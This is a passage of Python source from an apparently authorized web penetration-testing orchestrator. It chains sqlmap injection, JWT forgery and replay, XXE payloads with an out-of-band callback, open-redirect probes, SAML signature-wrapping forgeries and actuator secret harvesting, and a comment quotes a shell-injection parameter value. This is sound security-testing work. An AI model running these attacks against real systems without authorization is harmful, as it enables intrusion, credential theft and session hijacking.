    post_forms  = sum(1 for f in all_forms if f["method"] == "POST")
    engine_label = "scoped-HTTP" if scope_locked else "lightpanda" if lp else "HTTP-fallback"
    log("info", f"{engine_label}: {total_forms} forms found ({post_forms} POST) across {len(seed_urls[:30])} pages")
    if rejected_form_actions:
        log("warn", f"POST discovery: rejected {rejected_form_actions} off-scope form action(s)")
    log("ok",   f"All forms → {lp_forms_file}")

    # ── Step 2: arjun POST param brute-force ─────────────────────────────────
    # Prefer actual POST actions, then HTML seeds. Hidden-parameter probing is
    # bounded separately from passive form extraction, which still reads all
    # selected pages above.
    arjun_failed = False
    if _which("arjun"):
        arjun_candidates = []
        seen_arjun_targets = set()
        for url in post_urls + seed_urls:
            key = normalize_url(url)
            if (key is None or key in seen_arjun_targets
                    or not _discovery_url_allowed(key)):
                continue
            seen_arjun_targets.add(key)
            arjun_candidates.append(key)
        try:
            arjun_limit = int(os.environ.get("ARJUN_POST_MAX_URLS", "5"))
            if arjun_limit < 0:
                raise ValueError("negative URL limit")
        except (TypeError, ValueError):
            arjun_limit = 5
            _mark_degraded("arjun", "POST URL limit invalid (ARJUN_POST_MAX_URLS); using safe default of 5 URLs")
        arjun_targets = arjun_candidates[:arjun_limit] if arjun_limit else arjun_candidates
        if arjun_limit and len(arjun_candidates) > arjun_limit:
            _mark_degraded("arjun", f"POST URL surface capped: probed {arjun_limit} of "
                           f"{len(arjun_candidates)} candidate URLs (set ARJUN_POST_MAX_URLS=0 for unlimited)")
        targets_file  = os.path.join(params_dir, "arjun_post_targets.txt")
        arjun_post_out = os.path.join(params_dir, "arjun_post.json")

        with open(targets_file, "w") as tf:
            tf.write("\n".join(arjun_targets))

        # Shell-injection hardening: shlex.quote the operator-supplied cookie
        # value (interpolated into a /bin/sh -c string below). A `"`/`$()`/`;`
        # in --cookie would otherwise break out of the command.
        cookie_flag = f"--headers {shlex.quote('Cookie: ' + cookies)}" if cookies else ""
        redirect_flag = "--disable-redirects " if scope_locked else ""
        ok_arjun, out_arjun = run_cmd(
            # Explicit small wordlist and serial six-second pacing replace the
            # implicit 25k-word/random stable mode without increasing request
            # concurrency or its maximum cadence. The command keeps its 600s budget.
            f'arjun -i {shlex.quote(targets_file)} -m POST -w small '
            f'--rate-limit 1 -t 1 -d 6 {redirect_flag}{cookie_flag} '
            f'-oJ {shlex.quote(arjun_post_out)}',
            timeout=600,
        )
        arjun_failed = not ok_arjun
        if arjun_failed:
            _mark_degraded("arjun", "POST parameter discovery command failed or timed out; coverage incomplete")
            log("warn", "Arjun POST failed — retaining form/partial output; discovery incomplete")
            # A prior zero-result marker must not make this failed attempt look
            # clean to SQLmap's preflight/resume checks.
            try:
                os.remove(os.path.join(params_dir, "post_params_done.marker"))
            except FileNotFoundError:
                pass
            except OSError as exc:
                log("warn", f"Could not invalidate POST completion marker: {exc}")
        if os.path.isfile(arjun_post_out):
            try:
                data = _json.load(open(arjun_post_out))
                new_from_arjun = 0
                for url, info in data.items():
                    if not _discovery_url_allowed(url):
                        log("warn", f"POST discovery: rejected off-scope arjun result {url!r}")
                        continue
                    params = info.get("params", [])
                    if params:
                        new_from_arjun += 1
                        post_urls.append(url)
                        if url not in post_params:
                            post_params[url] = {"method": "POST", "params": params, "inputs": params}
                        else:
                            existing = post_params[url]["params"]
                            post_params[url]["params"] = list(dict.fromkeys(existing + params))
                log("info", f"arjun POST: {new_from_arjun} new endpoints with params")
            except Exception as e:
                log("warn", f"arjun POST JSON parse: {e}")
    else:
        log("warn", "arjun not installed — skipping POST param brute-force (pip3 install arjun)")

    # Final fail-closed boundary immediately before persistence and active
    # sqlmap use.  This also protects against future producer changes above.
    post_params = {
        url: info for url, info in post_params.items()
        if _discovery_url_allowed(url)
    }
    post_urls = [
        url for url in post_urls
        if _discovery_url_allowed(url)
    ]

    if not post_params and not post_urls:
        discovery_ok = not fetch_errors and not arjun_failed
        log("info" if discovery_ok else "warn", "No POST parameters discovered" if discovery_ok
            else "POST parameter discovery incomplete — no parameters recovered")
        # v9.24 — record that discovery completed (0 forms) so the sqlmap
        # preflight does not re-render the same pages with lightpanda a second
        # time. ``post_params.json`` is never written on the empty path, so use
        # a sentinel marker as the "already ran this session" signal.
        if discovery_ok:
            try:
                with open(os.path.join(params_dir, "post_params_done.marker"), "w") as mk:
                    mk.write("0\n")
            except OSError:
                pass
        _brain_phase_complete("POST-PARAMS", discovery_ok,
                              detail=f"target={domain} found=0 fetch_errors={len(fetch_errors)} arjun_failed={int(arjun_failed)}")
        return False

    # ── Write results ────────────────────────────────────────────────────────
    post_params_file = os.path.join(params_dir, "post_params.json")
    with open(post_params_file, "w") as pf:
        _json.dump(post_params, pf, indent=2)

    post_urls_file = os.path.join(params_dir, "post_urls.txt")
    with open(post_urls_file, "w") as uf:
        uf.write("\n".join(list(dict.fromkeys(post_urls))))

    log("ok",  f"POST endpoints: {len(post_params)} with params → {post_params_file}")

    # Print summary table
    for url, info in list(post_params.items())[:10]:
        params_preview = ", ".join(info["params"][:6])
        if len(info["params"]) > 6:
            params_preview += f" (+{len(info['params'])-6} more)"
        log("info", f"  POST {url}  params=[{params_preview}]")

    # ── Step 3: sqlmap --data on POST candidates ──────────────────────────────
    post_tested = 0
    post_skipped = 0
    if _which("sqlmap") and post_params:
        findings_dir  = _resolve_findings_dir(domain, create=True)
        sqli_post_dir = os.path.join(findings_dir, "sqlmap_post")
        os.makedirs(sqli_post_dir, exist_ok=True)
        # Shell-injection hardening: shlex.quote the operator-supplied cookie
        # (interpolated into a /bin/sh -c string below).
        cookie_opt = f"--cookie={shlex.quote(cookies)}" if cookies else ""
        redirect_opt = "--ignore-redirects " if scope_locked else ""

        # audit-fix (finding 2): iterate ALL discovered POST endpoints. The
        # per-call ``--timeout=10`` + run_cmd timeout already bound total runtime,
        # so the old ``[:10]`` insertion-order cap only served to silently drop
        # endpoints (and over-report coverage). SQLMAP_POST_MAX==0 means no cap;
        # if a positive cap is ever reintroduced, the skipped count is surfaced
        # in _brain_phase_complete below.
        post_items = list(post_params.items())
        if SQLMAP_POST_MAX and len(post_items) > SQLMAP_POST_MAX:
            post_skipped = len(post_items) - SQLMAP_POST_MAX
            post_items = post_items[:SQLMAP_POST_MAX]
            log("warn", f"sqlmap POST endpoints capped at {SQLMAP_POST_MAX} "
                        f"({post_skipped} skipped)")
            _mark_degraded("sqlmap", f"POST endpoints capped: tested {SQLMAP_POST_MAX} of {len(post_params)}")
        post_tested = len(post_items)

        injectable_count = 0
        for url, info in post_items:
            params_str = "&".join(f"{p}=1" for p in info["params"][:8])
            safe_name  = (url.replace("https://", "").replace("http://", "")
                             .replace("/", "_").replace(":", "_"))[:60]
            out_file   = os.path.join(sqli_post_dir, f"{safe_name}.txt")

            log("info", f"sqlmap POST → {url}  data={params_str[:80]}")
            # Shell-injection hardening (audit-fix): `url` is a target-served
            # HTML form action and `params_str` is built from raw <input> name
            # attributes / arjun-discovered param names — both attacker-
            # controlled. A param named  x";id #  or an action with $(...) would
            # break out of the old double-quoted clause. shlex.quote every
            # interpolated value, matching the request-file sibling.
            ok2, out2 = run_cmd(
                f'sqlmap -u {shlex.quote(url)} --data={shlex.quote(params_str)} '
                f'--method POST --batch --level=3 --risk=2 '
                f'--random-agent --timeout=10 {redirect_opt}{cookie_opt} '
                f'--output-dir={shlex.quote(sqli_post_dir)} -o {shlex.quote(out_file)}',
                timeout=600,
            )
            if "injectable" in out2.lower() or "injection" in out2.lower():
                log("crit", f"POST SQLi FOUND: {url}  data={params_str}")
                injectable_count += 1

        if injectable_count:
            log("crit", f"Total injectable POST endpoints: {injectable_count} → {sqli_post_dir}")
        else:
            log("ok", f"sqlmap POST scan complete → {sqli_post_dir}")
    else:
        if not _which("sqlmap"):
            log("warn", "sqlmap not installed — skipping POST SQLi check")

    _brain_phase_complete(
        "POST-PARAMS",
        not fetch_errors and not arjun_failed,
        detail=(f"target={domain} engine={engine_label} "
                f"forms={total_forms} post_endpoints={len(post_params)} "
                f"post_urls={len(post_urls)} "
                f"sqlmap_tested={post_tested} sqlmap_skipped={post_skipped} "
                f"fetch_errors={len(fetch_errors)} arjun_failed={int(arjun_failed)}"),
        artifacts={"post_params": post_params_file, "lp_forms": lp_forms_file},
    )
    return True


# ── NEW: JWT Audit ──────────────────────────────────────────────────────────────

def _check_waf_block(findings_dir: str, url: str, response, already_recorded: bool) -> bool:
    """Fix Round 3 (Critical #2): shared bot-management/WAF-block coverage
    check for every Task-9 phase issuing live requests via
    tls_impersonation.get_client(...). tls_impersonation.detect_bot_management
    / record_waf_block were fully implemented and tested (Task 2) but never
    called anywhere — a phase silently reporting zero findings after a
    Cloudflare/Akamai/F5 403/429/503 mid-scan is indistinguishable from a
    genuinely clean target without this.

    Recorded at MOST ONCE per phase (threaded via the `already_recorded`
    flag callers pass back in on every call) -- the goal is operator
    visibility into "this phase got blocked", not an exhaustive per-request
    WAF fingerprint log. `response` may be None (a module's result object
    doesn't always carry the raw HTTP response) -- degrades to a no-op.
    Returns the (possibly updated) already_recorded flag for the caller to
    thread through its loop."""
    if already_recorded or response is None:
        return already_recorded
    import tls_impersonation
    product = tls_impersonation.detect_bot_management(response)
    if product:
        tls_impersonation.record_waf_block(findings_dir, url, product)
        return True
    return already_recorded


def _jwt_artifact_search_paths(recon_dir: str, findings_dir: str) -> list[str]:
    """Return JWT evidence sources, excluding unproven SecretFinder output."""
    js_dir = os.path.join(recon_dir, "js")
    paths = [
        os.path.join(recon_dir, "live", "httpx_full.txt"),
        os.path.join(findings_dir, "nuclei_findings.txt"),
        os.path.join(js_dir, "jsluice_secrets.txt"),
    ]
    if _secretfinder_artifact_is_current(js_dir):
        paths.append(os.path.join(js_dir, "secretfinder.txt"))
    return paths


def run_jwt_audit(domain: str) -> bool:
    """
    Collect JWTs from recon artifacts and run jwt_tool:
    - Algorithm confusion (alg=none, RS256→HS256)
    - Weak secret cracking with wordlist
    - Full claims decode + flag check
    """
    log("phase", f"JWT AUDIT: {domain}")
    recon_dir   = _resolve_recon_dir(domain)
    findings_dir = _resolve_findings_dir(domain, create=True)
    jwt_dir     = os.path.join(findings_dir, "jwt")
    os.makedirs(jwt_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("JWT AUDIT", f"target={domain}")

    jwt_tool_py = _tool_bin("jwt_tool")

    if not os.path.isfile(jwt_tool_py):
        log("warn", f"jwt_tool not found at {jwt_tool_py}")
        log("info", "Install: git clone https://github.com/ticarpi/jwt_tool.git ~/jwt_tool")
        _brain_phase_complete("JWT AUDIT", False, detail=f"target={domain} jwt_tool unavailable")
        return False

    # Collect JWTs from all recon/findings artifacts
    import re
    jwt_pattern = re.compile(r'(eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})')
    found_jwts  = {}

    search_paths = _jwt_artifact_search_paths(recon_dir, findings_dir)
    secretfinder_path = os.path.join(recon_dir, "js", "secretfinder.txt")
    if os.path.isfile(secretfinder_path) and secretfinder_path not in search_paths:
        log("warn", "Ignoring stale/unproven secretfinder.txt during JWT collection")

    for fpath in search_paths:
        if os.path.isfile(fpath):
            for line in open(fpath, errors="ignore"):
                for m in jwt_pattern.finditer(line):
                    tok = m.group(1)
                    if tok not in found_jwts:
                        found_jwts[tok] = fpath

    if not found_jwts:
        log("info", "No JWTs found in recon artifacts")
        return True

    log("info", f"Found {len(found_jwts)} unique JWT(s) — running jwt_tool...")

    jwt_wordlist = os.path.join(WORDLIST_DIR, "jwt-secrets.txt")
    if not os.path.isfile(jwt_wordlist):
        log("warn", "jwt-secrets.txt not found — run --setup-wordlists first")
        jwt_wordlist = ""

    for i, (token, source) in enumerate(list(found_jwts.items())[:10]):
        token_file = os.path.join(jwt_dir, f"jwt_{i+1}.txt")
        result_file = os.path.join(jwt_dir, f"jwt_{i+1}_results.txt")
        with open(token_file, "w") as f:
            f.write(token + "\n")

        log("info", f"JWT {i+1}: {token[:40]}... (from {os.path.basename(source)})")
        results = [f"# JWT {i+1} from {source}\n# Token: {token[:60]}...\n"]

        # Decode + flag check
        ok, out = run_cmd(
            f'python3 "{jwt_tool_py}" "{token}" -d 2>/dev/null',
            timeout=15
        )
        results.append(f"## Decode\n{out}\n")

        # alg=none attack
        ok2, out2 = run_cmd(
            f'python3 "{jwt_tool_py}" "{token}" -X a 2>/dev/null',
            timeout=15
        )
        results.append(f"## alg=none\n{out2}\n")
        # `jwt_tool -X a` (no -t) only *generates* a forged alg=none token
        # locally — it never sends it to the server, so it proves nothing
        # about acceptance. The old "TAMPERED"/"forged" substring match fired
        # on every token. Emit an informational replay candidate instead of a
        # crit; confirm acceptance manually (or via -t URL with a -cv canary).
        log("info", f"JWT {i+1}: alg=none forge candidate generated — replay against a live endpoint to confirm acceptance")

        # RS256→HS256 confusion
        ok3, out3 = run_cmd(
            f'python3 "{jwt_tool_py}" "{token}" -X k 2>/dev/null',
            timeout=15
        )
        results.append(f"## RS256→HS256 confusion\n{out3}\n")

        # jwt_kid_injection: real JWKS-sourced key confusion + kid injection +
        # live-replay confirmation (extends the jwt_tool-only coverage above).
        import jwt_kid_injection
        import tls_impersonation
        jwt_client = tls_impersonation.get_client(fingerprint="chrome124")
        issuer_guess = f"https://{domain}"
        jwks_keys = jwt_kid_injection.discover_jwks(jwt_client, issuer_guess)
        if jwks_keys:
            forged = jwt_kid_injection.try_rs256_to_hs256(token, jwks_keys)
            if forged:
                results.append(f"## JWKS-sourced RS256->HS256 forged token\n{forged}\n")
                # friends full-tool review F7: actually REPLAY the forged token against
                # candidate authenticated endpoints (confirm_replay's conservative 3-way
                # baseline). Only a real acceptance becomes a finding; otherwise it stays
                # a manual-review lead. Bounded + fail-closed, so no hang / fabrication.
                replay_targets = []
                try:
                    for _un in ("api_endpoints.txt", "with_params.txt"):
                        _uf = os.path.join(recon_dir, "urls", _un)
                        if os.path.isfile(_uf):
                            with open(_uf, errors="replace") as _f:
                                replay_targets += [l.strip() for l in _f
                                                   if l.strip().startswith("http")]
                        if len(replay_targets) >= 15:
                            break
                    replay_targets = replay_targets[:15]
                except OSError:
                    replay_targets = []
                hit = jwt_kid_injection.confirm_replay_any(
                    jwt_client, replay_targets, forged, token) if replay_targets else None
                if hit:
                    endpoint, detail = hit
                    log("crit", f"JWT {i+1}: RS256->HS256 key confusion CONFIRMED on {endpoint} — {detail}")
                    with open(os.path.join(jwt_dir, "jwt_confirmed.txt"), "a") as _cf:
                        _cf.write(f"[JWT-KEY-CONFUSION-CONFIRMED] {endpoint} :: "
                                  f"RS256->HS256 JWKS confusion — forged token accepted ({detail})\n")
                    results.append(f"## RS256->HS256 CONFIRMED via replay on {endpoint}\n{detail}\n")
                else:
                    log("info", f"JWT {i+1}: JWKS-sourced HS256-confusion token forged — "
                                f"no replay confirmation ({'no candidate endpoints' if not replay_targets else 'not accepted'}); manual replay lead")
        kid_candidates = jwt_kid_injection.build_kid_injection_candidates(token)
        if kid_candidates:
            results.append(f"## kid-header injection candidates\n{kid_candidates}\n")

        # Weak secret crack
        if jwt_wordlist:
            ok4, out4 = run_cmd(
                f'python3 "{jwt_tool_py}" "{token}" -C -d "{jwt_wordlist}" 2>/dev/null',
                timeout=120,
                watch_file=jwt_dir,
                watch_phase="JWT AUDIT"
            )
            results.append(f"## Secret crack\n{out4}\n")
            if "SECRET FOUND" in out4 or "secret found" in out4.lower():
                log("crit", f"JWT {i+1}: WEAK SECRET CRACKED!")
                # A cracked signing secret is EMPIRICALLY confirmed (jwt_tool
                # brute-forced the real HS256 key), unlike the alg=none/kid
                # forge candidates which only prove local generation. Emit it as
                # a structured finding to the canonical jwt/jwt_confirmed.txt so
                # it survives the reporter's exemption of the per-token narrative
                # dumps (jwt_<N>*.txt); the `CONFIRMED` keyword scores CRITICAL.
                confirmed_file = os.path.join(jwt_dir, "jwt_confirmed.txt")
                with open(confirmed_file, "a") as cf:
                    cf.write(
                        f"[JWT-WEAK-SECRET-CONFIRMED] token={token[:60]}... "
                        f"source={source} :: jwt_tool -C brute-forced the HS256 signing secret\n"
                    )

        with open(result_file, "w") as f:
            f.write("\n".join(results))

    log("ok", f"JWT audit complete → {jwt_dir}")
    _brain_phase_complete(
        "JWT AUDIT",
        True,
        detail=f"target={domain} tokens={len(found_jwts)}",
        artifacts={"jwt": jwt_dir},
    )
    return True


def run_xxe_hunt(domain: str) -> bool:
    """XXE probing: content-type swap (always) + blind-OOB confirmation via a
    spawned interactsh session (whenever the binary/token is available) +
    upload-vector probing (only when scanner.sh's own upload-candidate
    discovery — findings/upload/active_upload_probe.txt — found something;
    this module has no independent upload-endpoint discovery of its own)."""
    import xxe_hunt
    import tls_impersonation
    import interactsh_client

    log("phase", f"XXE HUNT: {domain}")
    findings_dir = _resolve_findings_dir(domain, create=True)
    xxe_dir = os.path.join(findings_dir, "xxe")
    os.makedirs(xxe_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("XXE HUNT", f"target={domain}")

    urls_file = os.path.join(_resolve_recon_dir(domain), "urls", "with_params.txt")
    if not os.path.isfile(urls_file):
        _brain_phase_complete("XXE HUNT", False, detail=f"target={domain} no urls with params")
        return False

    client = tls_impersonation.get_client(fingerprint=tls_impersonation.select_fingerprint(domain))
    session = interactsh_client.spawn(log_dir=xxe_dir)

    confirmed, candidates = 0, 0
    out_path = os.path.join(xxe_dir, "findings.txt")
    oob_sent = 0
    waf_recorded = False
    for url in _collect_urls_from_file(urls_file, strip_query=False, limit=100):
        result = xxe_hunt.probe_content_type_swap(client, url, {})
        waf_recorded = _check_waf_block(findings_dir, url, result.response, waf_recorded)
        if result.verdict == "confirmed":
            confirmed += 1
            with open(out_path, "a") as f:
                f.write(f"[XXE-CONFIRMED] {url} | {result.evidence}\n")
        elif result.verdict == "candidate":
            candidates += 1
            with open(out_path, "a") as f:
                f.write(f"[XXE-CANDIDATE] {url} | {result.evidence}\n")

        # Blind-OOB variant: probe_content_type_swap (above) only ever sends
        # the fixed in-band file:///etc/passwd payload, so a target that
        # resolves the external entity but never reflects its content back
        # (the classic blind-XXE case) is invisible to it. Send a second,
        # separate content-type-swap request per URL with an entity pointing
        # at THIS session's real, interactsh-issued canary domain
        # (session.url) instead. session.token is only ever non-empty when
        # interactsh-client actually confirmed a correlation domain from its
        # own startup banner (see interactsh_client.spawn's docstring) — an
        # empty token means "no real OOB channel available", not "match
        # everything", so it must gate this block.
        if session is not None and session.token:
            oob_payload = (
                '<?xml version="1.0"?>'
                f'<!DOCTYPE root [<!ENTITY xxe SYSTEM "{session.url}/xxe-callback">]>'
                "<root>&xxe;</root>"
            )
            oob_response = client.post(url, headers={"Content-Type": "application/xml"}, data=oob_payload)
            waf_recorded = _check_waf_block(findings_dir, url, oob_response, waf_recorded)
            oob_sent += 1

    if session is not None and session.token and oob_sent:
        # interactsh-client assigns ONE correlation domain per spawned session
        # (not one per HTTP request), so a callback proves at least one of the
        # oob_sent URLs resolved the external entity out-of-band — the same
        # coarse, whole-batch attribution hunt.py's existing Log4Shell OOB step
        # (run_rce_scan, ~line 5850) already relies on for the identical reason.
        log("info", f"XXE: waiting for blind-OOB callback(s) ({oob_sent} URL(s) probed)...")
        time.sleep(8)
        oob_result = xxe_hunt.confirm_blind_oob(session, session.token)
        if oob_result.verdict == "confirmed":
            confirmed += 1
            with open(out_path, "a") as f:
                f.write(f"[XXE-OOB-CONFIRMED] {oob_sent} URL(s) probed via {session.url} | {oob_result.evidence}\n")

    # Upload-vector XXE: only run against endpoints scanner.sh's own upload
    # discovery (Check "upload" → findings/upload/active_upload_probe.txt) has
    # already found. This module does not implement its own upload-endpoint
    # discovery — fabricating one here would violate this codebase's
    # anti-fabrication discipline, so we degrade gracefully instead.
    upload_candidates_file = os.path.join(findings_dir, "upload", "active_upload_probe.txt")
    upload_urls: list[str] = []
    if os.path.isfile(upload_candidates_file):
        seen_upload: set[str] = set()
        with open(upload_candidates_file, errors="ignore") as f:
            for line in f:
                tokens = line.split()
                if len(tokens) > 1 and tokens[1].startswith(("http://", "https://")) and tokens[1] not in seen_upload:
                    seen_upload.add(tokens[1])
                    upload_urls.append(tokens[1])

    upload_probed = 0
    if upload_urls:
        for endpoint in upload_urls[:20]:
            upload_result = xxe_hunt.probe_upload_xxe(client, endpoint, doc_type="svg")
            waf_recorded = _check_waf_block(findings_dir, endpoint, upload_result.response, waf_recorded)
            upload_probed += 1
            if upload_result.verdict == "confirmed":
                confirmed += 1
                with open(out_path, "a") as f:
                    f.write(f"[XXE-UPLOAD-CONFIRMED] {endpoint} | {upload_result.evidence}\n")
            elif upload_result.verdict == "candidate":
                candidates += 1
                with open(out_path, "a") as f:
                    f.write(f"[XXE-UPLOAD-CANDIDATE] {endpoint} | {upload_result.evidence}\n")
    else:
        log("info", "XXE hunt: no discovered upload endpoints "
                     "(findings/upload/active_upload_probe.txt missing/empty, or scanner.sh's "
                     "upload check was skipped) — upload-vector XXE skipped")

    if session is not None:
        session.stop()

    _brain_phase_complete("XXE HUNT", True,
                           detail=(f"target={domain} confirmed={confirmed} candidates={candidates} "
                                   f"oob_probed={oob_sent} upload_probed={upload_probed}"),
                           artifacts={"xxe": xxe_dir})
    return True


def run_open_redirect_hunt(domain: str) -> bool:
    """Generic parametric open-redirect fuzzing."""
    import open_redirect_hunt
    import tls_impersonation

    log("phase", f"OPEN REDIRECT HUNT: {domain}")
    findings_dir = _resolve_findings_dir(domain, create=True)
    redirects_dir = os.path.join(findings_dir, "redirects")
    os.makedirs(redirects_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("OPEN REDIRECT HUNT", f"target={domain}")

    urls_file = os.path.join(_resolve_recon_dir(domain), "urls", "with_params.txt")
    if not os.path.isfile(urls_file):
        _brain_phase_complete("OPEN REDIRECT HUNT", False, detail=f"target={domain} no urls with params")
        return False

    client = tls_impersonation.get_client(fingerprint=tls_impersonation.select_fingerprint(domain))
    attacker_host = os.environ.get("VAPT_REDIRECT_CANARY_HOST", "burpcollaborator.example")

    confirmed = 0
    out_path = os.path.join(redirects_dir, "findings.txt")
    waf_recorded = False
    for url in _collect_urls_from_file(urls_file, strip_query=False, limit=200):
        for param in open_redirect_hunt.extract_redirect_params(url):
            result = open_redirect_hunt.probe_url(client, url, param, attacker_host)
            waf_recorded = _check_waf_block(findings_dir, url, result.response, waf_recorded)
            if result.confirmed:
                confirmed += 1
                with open(out_path, "a") as f:
                    f.write(f"[OPEN-REDIRECT-CONFIRMED] {url} | param={param} | location={result.location}\n")

    _brain_phase_complete("OPEN REDIRECT HUNT", True,
                           detail=f"target={domain} confirmed={confirmed}",
                           artifacts={"redirects": redirects_dir})
    return True


def run_saml_xsw(domain: str) -> bool:
    """SAML XSW1-8 forgery — requires an operator-supplied captured SAMLResponse."""
    import base64
    import saml_xsw_tester
    import tls_impersonation

    log("phase", f"SAML XSW: {domain}")
    findings_dir = _resolve_findings_dir(domain, create=True)
    saml_dir = os.path.join(findings_dir, "saml")
    endpoints_file = os.path.join(saml_dir, "endpoints.txt")
    if not os.path.isfile(endpoints_file):
        _brain_phase_complete("SAML XSW", False, detail=f"target={domain} Check 7 has not run yet")
        return False
    if _brain and _brain.enabled:
        _brain.phase_start("SAML XSW", f"target={domain}")

    captured_path = os.environ.get("VAPT_SAML_CAPTURED_RESPONSE", "")
    assertion_xml = saml_xsw_tester.load_captured_assertion(captured_path) if captured_path else None
    if assertion_xml is None:
        log("info", "SAML XSW: no captured SAMLResponse supplied (VAPT_SAML_CAPTURED_RESPONSE) — "
                     "skipping forgery, manual capture required")
        _brain_phase_complete("SAML XSW", True, detail=f"target={domain} skipped: no captured assertion")
        return True

    # Pick the real ACS/login endpoint out of everything Check 7 discovered
    # (endpoints.txt also holds /saml/metadata, /adfs/ls, /sso/saml, etc.) —
    # mirrors scanner.sh's own ACS_URL selection (Check 7:
    # `grep "saml/acs\|saml/login"`) instead of blindly taking the 2nd
    # whitespace token of the WHOLE file, which picked whichever endpoint
    # scanner.sh happened to discover first (not necessarily the real ACS).
    _acs_marker_re = re.compile(r"(?i)saml/acs|saml/login")
    acs_url = ""
    with open(endpoints_file, errors="ignore") as f:
        for line in f:
            if _acs_marker_re.search(line):
                tokens = line.split()
                if len(tokens) > 1:
                    acs_url = tokens[1]
                break
    if not acs_url:
        log("info", "SAML XSW: no ACS/login-shaped endpoint discovered by scanner.sh Check 7 — "
                     "skipping forgery (would otherwise forge against an unrelated SAML endpoint)")
        _brain_phase_complete("SAML XSW", True, detail=f"target={domain} skipped: no ACS/login endpoint discovered")
        return True

    client = tls_impersonation.get_client(fingerprint="chrome124")
    # An empty resource_url is tolerated here (not an early skip): the loop
    # still lets WAF-block detection observe each ACS response, and
    # confirm_new_session itself guards the empty-URL case rather than calling
    # client.get("") (which would raise in the real HTTP client).
    resource_url = os.environ.get("VAPT_SAML_PROTECTED_RESOURCE", "")

    confirmed_variants = []
    waf_recorded = False
    for name, xml in saml_xsw_tester.generate_xsw_variants(assertion_xml).items():
        forged_b64 = base64.b64encode(xml.encode()).decode()
        result = saml_xsw_tester.confirm_new_session(client, acs_url, forged_b64, resource_url)
        waf_recorded = _check_waf_block(findings_dir, acs_url, result.response, waf_recorded)
        if result.confirmed:
            confirmed_variants.append(name)

    out_path = os.path.join(saml_dir, "xsw_findings.txt")
    with open(out_path, "a") as f:
        for name in confirmed_variants:
            f.write(f"[SAML-XSW-CONFIRMED] variant={name}\n")

    _brain_phase_complete("SAML XSW", True,
                           detail=f"target={domain} confirmed_variants={confirmed_variants}",
                           artifacts={"saml": saml_dir})
    return True


def run_actuator_probe(domain: str) -> bool:
    """SpEL oracle + Jolokia reachability + actuator/env secret parsing."""
    import springboot_actuator_probe
    import tls_impersonation

    log("phase", f"ACTUATOR PROBE: {domain}")
    findings_dir = _resolve_findings_dir(domain, create=True)
    exposure_file = os.path.join(_resolve_recon_dir(domain), "urls", "sensitive_paths.txt")
    if not os.path.isfile(exposure_file):
        _brain_phase_complete("ACTUATOR PROBE", False, detail=f"target={domain} no recon.sh Phase 9 output")
        return False
    if _brain and _brain.enabled:
        _brain.phase_start("ACTUATOR PROBE", f"target={domain}")

    client = tls_impersonation.get_client(fingerprint="chrome124")
    actuator_urls = [line.strip() for line in open(exposure_file) if "actuator" in line or "jolokia" in line]

    out_dir = os.path.join(findings_dir, "actuator")
    os.makedirs(out_dir, exist_ok=True)
    out_path = os.path.join(out_dir, "findings.txt")
    confirmed = candidates = jolokia_reachable = 0
    waf_recorded = False

    for url in actuator_urls:
        if "jolokia" in url.lower():
            # Jolokia's MBean-listing endpoint is a JMX-over-HTTP bridge, not a
            # Spring-SpEL sink — check_spel_injection's ?expr= probe is
            # meaningless against it. check_jolokia_reachability proves the RCE
            # PRECONDITION (Jolokia reachable + MBeans listable) without
            # executing anything, so it is logged as an info-severity coverage
            # note and never auto-escalated to a confirmed/candidate finding
            # on its own.
            jolokia_result = springboot_actuator_probe.check_jolokia_reachability(client, url)
            waf_recorded = _check_waf_block(findings_dir, url, jolokia_result.response, waf_recorded)
            if jolokia_result.reachable:
                jolokia_reachable += 1
                with open(out_path, "a") as f:
                    f.write(f"[JOLOKIA-REACHABLE] {url} | mbean_count={jolokia_result.mbean_count}\n")
            continue

        if "env" in url:
            resp = client.get(url)
            waf_recorded = _check_waf_block(findings_dir, url, resp, waf_recorded)
            try:
                secrets = springboot_actuator_probe.parse_actuator_env_secrets(resp.json())
            except Exception:
                secrets = []
            for hit in secrets:
                confirmed += 1
                with open(out_path, "a") as f:
                    f.write(f"[ACTUATOR-ENV-SECRET-CONFIRMED] {url} | {hit}\n")
        spel_result = springboot_actuator_probe.check_spel_injection(client, url)
        waf_recorded = _check_waf_block(findings_dir, url, spel_result.response, waf_recorded)
        if spel_result.verdict == "confirmed":
            confirmed += 1
            with open(out_path, "a") as f:
                f.write(f"[SPEL-CONFIRMED] {url} | {spel_result.detail}\n")
        elif spel_result.verdict == "candidate":
            candidates += 1
            with open(out_path, "a") as f:
                f.write(f"[SPEL-CANDIDATE] {url} | {spel_result.detail}\n")

    _brain_phase_complete("ACTUATOR PROBE", True,
                           detail=(f"target={domain} confirmed={confirmed} candidates={candidates} "
                                   f"jolokia_reachable={jolokia_reachable}"),
                           artifacts={"actuator": out_dir})
    return True


# RFC 4515 auth-failure shapes a login/search endpoint typically renders when
# the query legitimately fails. Mirrors har_vapt_engine._is_success_response's
# negative-marker list (same idea, applied to an HTML login response instead
# of a JSON API body) — used below so an always-true bypass payload's response
# has to affirmatively look UN-failed, not merely differ from the baseline.
_LDAP_AUTH_FAILURE_MARKERS = (
    "invalid session", "invalid_session", "session expired", "not authenticated",
    "authentication required", "unauthorized", "please log in", "please login",
    "invalid credentials", "login failed", "access denied", "incorrect password",
)

# Fix Round 3 (Critical #1): a bare "a Set-Cookie header appeared that wasn't
# on the baseline" is gameable by ANY unrelated cookie a page happens to set —
# a Google Analytics _ga cookie, a CSRF token minted fresh on every page load
# including a failed login, etc. Explicit reject-list checked FIRST (a name
# match here means "definitely not session evidence", full stop, even though
# some of these substrings — e.g. "token" in XSRF-TOKEN — would otherwise also
# match the session-shaped marker list below).
_LDAP_NON_AUTH_COOKIE_NAME_MARKERS = (
    "_ga", "_gid", "_gat", "_fbp", "_fbc", "csrftoken", "csrf-token", "csrf_token",
    "xsrf-token", "xsrf_token",
)
# Session/auth-cookie-shaped name markers (case-insensitive substring match).
# Covers JSESSIONID, PHPSESSID, ASP.NET_SessionId (all contain "sess"), plus
# generic "sid"/"auth"/"token"-named session cookies.
_LDAP_SESSION_COOKIE_NAME_MARKERS = ("sess", "sid", "auth", "token")


def _ldap_looks_like_session_cookie(name: str) -> bool:
    """True only for cookie names that plausibly carry session/auth state.

